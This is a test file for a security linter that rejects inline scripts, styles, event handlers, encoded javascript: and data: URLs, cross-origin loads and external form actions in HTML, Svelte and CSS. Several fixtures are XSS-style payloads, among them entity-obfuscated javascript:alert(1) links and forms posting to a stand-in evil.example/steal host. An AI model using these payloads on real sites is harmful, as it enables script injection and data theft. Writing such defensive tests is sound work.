import { describe, expect, it } from 'vitest';
import { findCssViolations, findHtmlViolations, findSvelteViolations } from './inline-code.js';

const page = (body: string, head = '') =>
	`<!doctype html><html lang="en"><head>${head}</head><body>${body}</body></html>`;

describe('findHtmlViolations', () => {
	it('accepts a page that loads only its own files', () => {
		const html = page(
			'<main class="a" data-ready="false"><img src="/logo.svg" alt="" /><a href="https://example.com/">out</a></main><script src="/_app/immutable/boot.abc.js"></script>',
			'<link href="/_app/immutable/assets/0.css" rel="stylesheet"><link rel="modulepreload" href="/_app/x.js">'
		);
		expect(findHtmlViolations(html)).toEqual([]);
	});

	it('refuses an inline script, with or without attributes', () => {
		expect(findHtmlViolations(page('<script>alert(1)</script>'))).toEqual([
			'an inline <script> (no src attribute)'
		]);
		expect(findHtmlViolations(page('<script type="module">import "/x.js"</script>'))).toHaveLength(
			1
		);
	});

	it('refuses an inline style element and a style attribute', () => {
		expect(findHtmlViolations(page('<p>x</p>', '<style>p{color:red}</style>'))).toEqual([
			'an inline <style> element'
		]);
		expect(findHtmlViolations(page('<p style="color:red">x</p>'))).toEqual([
			'a style attribute on <p>'
		]);
		expect(findHtmlViolations(page("<p STYLE='color:red'>x</p>"))).toHaveLength(1);
		expect(findHtmlViolations(page('<p style=color:red>x</p>'))).toHaveLength(1);
	});

	it('does not mistake text or other attributes for a style attribute', () => {
		expect(findHtmlViolations(page('<p data-style="x" class="style">style="no"</p>'))).toEqual([]);
		expect(findHtmlViolations(page('<p title="a > b" class="ok">x</p>'))).toEqual([]);
	});

	it('refuses inline event handlers and javascript: URLs', () => {
		expect(findHtmlViolations(page('<button onclick="go()">x</button>'))).toEqual([
			'an inline event handler (onclick) on <button>'
		]);
		expect(findHtmlViolations(page('<a href="javascript:go()">x</a>'))).toEqual([
			'a javascript: URL in href on <a>'
		]);
	});

	it('TM-26 / SR-036: refuses HTML-entity-encoded javascript: and data: URLs in href and src', () => {
		for (const html of [
			page('<a href="&#106;avascript:alert(1)">x</a>'),
			page('<a href="&#x6a;avascript:alert(1)">x</a>'),
			page('<a href="&#106avascript:alert(1)">x</a>'),
			page('<a href="java&#x09;script:alert(1)">x</a>'),
			page('<a href="javascript&colon;alert(1)">x</a>'),
			page('<a href="&#01;javascript:alert(1)">x</a>'),
			page('<iframe src="&#x6a;avascript:alert(1)"></iframe>'),
			page('<a href="data:text/html,<script>alert(1)</script>">x</a>'),
			page('<a href="&#100;ata:text/html,hi">x</a>'),
			page('<img src="&#100;ata:image/svg+xml,x" alt="">')
		]) {
			expect(findHtmlViolations(html).length, html).toBeGreaterThan(0);
		}
	});

	it('TM-26 / SR-036: refuses iframe srcdoc, meta refresh, and external form action/formaction', () => {
		for (const html of [
			page('<iframe srcdoc="<script>alert(1)</script>"></iframe>'),
			page('<iframe srcdoc></iframe>'),
			page('', '<meta http-equiv="refresh" content="0;url=https://evil.example/">'),
			page('', '<meta http-equiv="REFRESH" content="5">'),
			page('<form action="https://evil.example/steal"></form>'),
			page('<form action="//evil.example/steal"></form>'),
			page('<form><button formaction="https://evil.example/steal">Go</button></form>'),
			page('<form><input type="submit" formaction="//evil.example/steal"></form>')
		]) {
			expect(findHtmlViolations(html).length, html).toBeGreaterThan(0);
		}
		// Same-origin actions stay allowed.
		expect(
			findHtmlViolations(
				page('<form action="/api/v1/x"><button formaction="/api/v1/y">Go</button></form>')
			)
		).toEqual([]);
	});

	it('TM-26 / SR-036: does not let <!-- inside a script block mask later HTML violations', () => {
		expect(
			findHtmlViolations(
				page(
					'<script src="/app.js">const s = "<!--";</script><p style="color:red">x</p><!-- end -->'
				)
			)
		).toEqual(['a style attribute on <p>']);
	});

	it('refuses anything loaded from another origin', () => {
		for (const html of [
			page('<script src="https://cdn.example/x.js"></script>'),
			page('<script src="//cdn.example/x.js"></script>'),
			page('', '<link rel="stylesheet" href="https://fonts.example/css">'),
			page('<img src="http://tracker.example/p.gif" alt="">'),
			page('<img src="/a.png" srcset="/a.png 1x, https://cdn.example/a2.png 2x" alt="">'),
			page('<img src="data:image/png;base64,AAAA" alt="">'),
			page('<iframe src="https://example.com/"></iframe>')
		]) {
			const violations = findHtmlViolations(html);
			expect(violations, html).toHaveLength(1);
			expect(violations[0]).toContain("outside the site's own origin");
		}
	});

	it('lets a link that only names an address name another origin', () => {
		expect(
			findHtmlViolations(
				page(
					'',
					'<link rel="canonical" href="https://ownrmm.com/"><link rel="license author" href="https://example.com/">'
				)
			)
		).toEqual([]);
	});

	it('still refuses a link that fetches, whatever else it names', () => {
		for (const head of [
			'<link rel="canonical stylesheet" href="https://cdn.example/a.css">',
			'<link rel="icon" href="https://cdn.example/i.ico">',
			'<link rel="preload" href="https://cdn.example/f.woff2">',
			'<link rel="manifest" href="https://cdn.example/m.json">',
			'<link href="https://cdn.example/a.css">'
		]) {
			expect(findHtmlViolations(page('', head)), head).toHaveLength(1);
		}
	});

	it('refuses a policy set in the page and a base element', () => {
		expect(
			findHtmlViolations(
				page('', '<meta http-equiv="Content-Security-Policy" content="default-src *">')
			)
		).toHaveLength(1);
		expect(findHtmlViolations(page('', '<base href="/x/">'))).toEqual(['a <base> element']);
	});

	it('ignores markup inside comments', () => {
		expect(findHtmlViolations(page('<!-- <script>no</script> <p style="x"> -->'))).toEqual([]);
	});

	it('reports every violation, not only the first', () => {
		expect(
			findHtmlViolations(page('<script>1</script><p style="x" onclick="y">z</p>'))
		).toHaveLength(3);
	});
});

describe('findSvelteViolations', () => {
	it('accepts classes, a script block and a style block', () => {
		const source =
			'<script lang="ts">const style = "x";</script>\n<p class="text-lg">hi</p>\n<style>p { color: red; }</style>';
		expect(findSvelteViolations(source)).toEqual([]);
	});

	it('refuses a style attribute in each of its forms', () => {
		expect(findSvelteViolations('<p style="color: red">x</p>')).toHaveLength(1);
		expect(findSvelteViolations('<p style={css}>x</p>')).toHaveLength(1);
		expect(findSvelteViolations("<p\n\tstyle='color: red'>x</p>")).toHaveLength(1);
	});

	it('refuses a style: directive', () => {
		expect(findSvelteViolations('<p style:color={c}>x</p>')).toEqual([
			'a style: directive in the markup'
		]);
	});

	it('refuses {@html}', () => {
		expect(findSvelteViolations('<p>{@html hostname}</p>')).toHaveLength(1);
	});

	it('TM-26 / SR-036: refuses Svelte 5 {style} shorthand and unquoted style= attributes', () => {
		expect(
			findSvelteViolations('<script>let style = "color:red";</script><p {style}>hi</p>')
		).toHaveLength(1);
		expect(findSvelteViolations('<p style=color:red>hi</p>')).toHaveLength(1);
		expect(findSvelteViolations('<p STYLE=color:red>hi</p>')).toHaveLength(1);
		// Text interpolation is not a style attribute.
		expect(findSvelteViolations('<p>Use {style} carefully</p>')).toEqual([]);
	});

	it('TM-26 / SR-036: parses <script>/<style> before comments so <!-- inside them cannot mask markup', () => {
		expect(
			findSvelteViolations(
				'<script>const s = "<!--";</script><p style="color:red">x</p><!-- end -->'
			)
		).toHaveLength(1);
		expect(
			findSvelteViolations('<style>/* <!-- */</style><p style:color={c}>x</p><!-- end -->')
		).toEqual(['a style: directive in the markup']);
		expect(
			findSvelteViolations('<!-- <p style="color:red">commented</p> --><p class="ok">hi</p>')
		).toEqual([]);
	});

	it('TM-26 / SR-036: refuses srcdoc, meta refresh, external form actions, and data:/javascript: URLs in Svelte', () => {
		for (const source of [
			'<iframe srcdoc="<script>alert(1)</script>"></iframe>',
			'<svelte:head><meta http-equiv="refresh" content="0;url=https://evil.example/"></svelte:head>',
			'<form action="https://evil.example/steal"></form>',
			'<button formaction="https://evil.example/steal">Go</button>',
			'<a href="data:text/html,hi">x</a>',
			'<a href="&#106;avascript:alert(1)">x</a>',
			'<iframe src="&#x6a;avascript:alert(1)"></iframe>'
		]) {
			expect(findSvelteViolations(source).length, source).toBeGreaterThan(0);
		}
	});
});

describe('findCssViolations', () => {
	it('accepts a stylesheet that uses only its own origin', () => {
		expect(
			findCssViolations('@font-face{src:url(/fonts/a.woff2)} .a{background:url("./b.svg")}')
		).toEqual([]);
	});

	it('refuses another origin and data: URLs', () => {
		expect(findCssViolations('.a{background:url(https://cdn.example/a.png)}')).toHaveLength(1);
		expect(findCssViolations(".a{background:url('//cdn.example/a.png')}")).toHaveLength(1);
		expect(findCssViolations('.a{background:url(data:image/png;base64,AAAA)}')).toHaveLength(1);
		expect(findCssViolations('@import url("https://fonts.example/css");')).toHaveLength(2);
		expect(findCssViolations('@import "https://fonts.example/css";')).toHaveLength(1);
	});

	it('ignores comments', () => {
		expect(findCssViolations('/* url(https://example.com/x) */ .a{color:red}')).toEqual([]);
	});
});
